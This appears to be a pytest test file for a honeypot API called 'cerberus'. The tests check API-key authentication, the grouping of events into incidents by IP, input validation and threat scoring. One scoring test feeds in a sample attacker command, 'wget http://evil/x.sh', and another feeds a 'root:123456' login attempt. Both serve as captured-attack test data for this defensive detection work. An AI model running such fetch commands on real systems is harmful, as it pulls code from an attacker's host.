import pytest
from fastapi.testclient import TestClient
from sqlalchemy.exc import IntegrityError

from cerberus.api import create_app
from cerberus.db import make_engine, make_session_factory
from cerberus.models import Incident

KEY = "cle-de-test-0123456789"
H = {"X-API-Key": KEY}


@pytest.fixture()
def env():
    engine = make_engine("sqlite://")
    sf = make_session_factory(engine)
    client = TestClient(create_app(sf, engine, KEY))
    client.post("/decoys", json={"name": "ssh-1", "kind": "ssh", "port": 2222}, headers=H)
    return client, sf


def ev(ip="203.0.113.7", **kw):
    return {"decoy": "ssh-1", "src_ip": ip, "action": "connect", **kw}


def test_refuses_to_start_without_real_key():
    engine = make_engine("sqlite://")
    with pytest.raises(ValueError):
        create_app(make_session_factory(engine), engine, "court")


def test_requires_api_key(env):
    c, _ = env
    assert c.post("/events", json=ev()).status_code == 401
    assert c.post("/events", json=ev(), headers={"X-API-Key": "mauvaise-cle-xxxxxxxx"}).status_code == 401
    assert c.get("/incidents").status_code == 401


def test_unknown_decoy_is_404(env):
    c, _ = env
    r = c.post("/events", json={**ev(), "decoy": "inconnu"}, headers=H)
    assert r.status_code == 404


def test_same_ip_reuses_incident_and_counts(env):
    c, _ = env
    r1 = c.post("/events", json=ev(), headers=H).json()
    r2 = c.post("/events", json=ev(action="login_attempt", payload="root:123456"), headers=H).json()
    assert r1["incident_id"] == r2["incident_id"]
    assert (r1["incident_event_count"], r2["incident_event_count"]) == (1, 2)
    r3 = c.post("/events", json=ev(ip="198.51.100.9"), headers=H).json()
    assert r3["incident_id"] != r1["incident_id"]


def test_invalid_ip_and_action_rejected(env):
    c, _ = env
    assert c.post("/events", json=ev(ip="pas-une-ip"), headers=H).status_code == 422
    assert c.post("/events", json=ev(ip="999.1.1.1"), headers=H).status_code == 422
    assert c.post("/events", json={**ev(), "action": "hack"}, headers=H).status_code == 422
    assert c.post("/events", json=ev(src_port=70000), headers=H).status_code == 422


def test_ipv6_is_normalized(env):
    c, _ = env
    a = c.post("/events", json=ev(ip="2001:DB8:0:0::1"), headers=H).json()
    b = c.post("/events", json=ev(ip="2001:db8::1"), headers=H).json()
    assert a["incident_id"] == b["incident_id"]


def test_payload_is_truncated(env):
    c, sf = env
    c.post("/events", json=ev(payload="A" * 100_000), headers=H)
    from cerberus.models import Event
    s = sf()
    assert len(s.query(Event).one().payload) == 4096


def test_closed_incident_is_not_reused(env):
    c, sf = env
    first = c.post("/events", json=ev(), headers=H).json()
    s = sf()
    s.get(Incident, first["incident_id"]).status = "closed"
    s.commit()
    second = c.post("/events", json=ev(), headers=H).json()
    assert second["incident_id"] != first["incident_id"]
    assert second["incident_event_count"] == 1


def test_database_forbids_two_open_incidents_for_one_ip(env):
    _, sf = env
    s = sf()
    s.add(Incident(src_ip="192.0.2.1")); s.commit()
    s.add(Incident(src_ip="192.0.2.1"))
    with pytest.raises(IntegrityError):
        s.commit()


def test_duplicate_decoy_name_is_409(env):
    c, _ = env
    r = c.post("/decoys", json={"name": "ssh-1", "kind": "ssh", "port": 2223}, headers=H)
    assert r.status_code == 409


def test_score_updates_through_api(env):
    c, _ = env
    r = c.post("/events", json=ev(action="command", payload="wget http://evil/x.sh"), headers=H).json()
    assert r["incident_score"] == 30 + 12 and r["incident_level"] == "medium"
    inc = c.get("/incidents", headers=H).json()[0]
    assert inc["score"] == 42 and inc["level"] == "medium"
    assert any("téléchargement" in x for x in inc["reasons"])


def test_ipv4_mapped_ipv6_merges_with_ipv4(env):
    c, _ = env
    a = c.post("/events", json=ev(ip="203.0.113.7"), headers=H).json()
    b = c.post("/events", json=ev(ip="::ffff:203.0.113.7"), headers=H).json()
    assert a["incident_id"] == b["incident_id"]
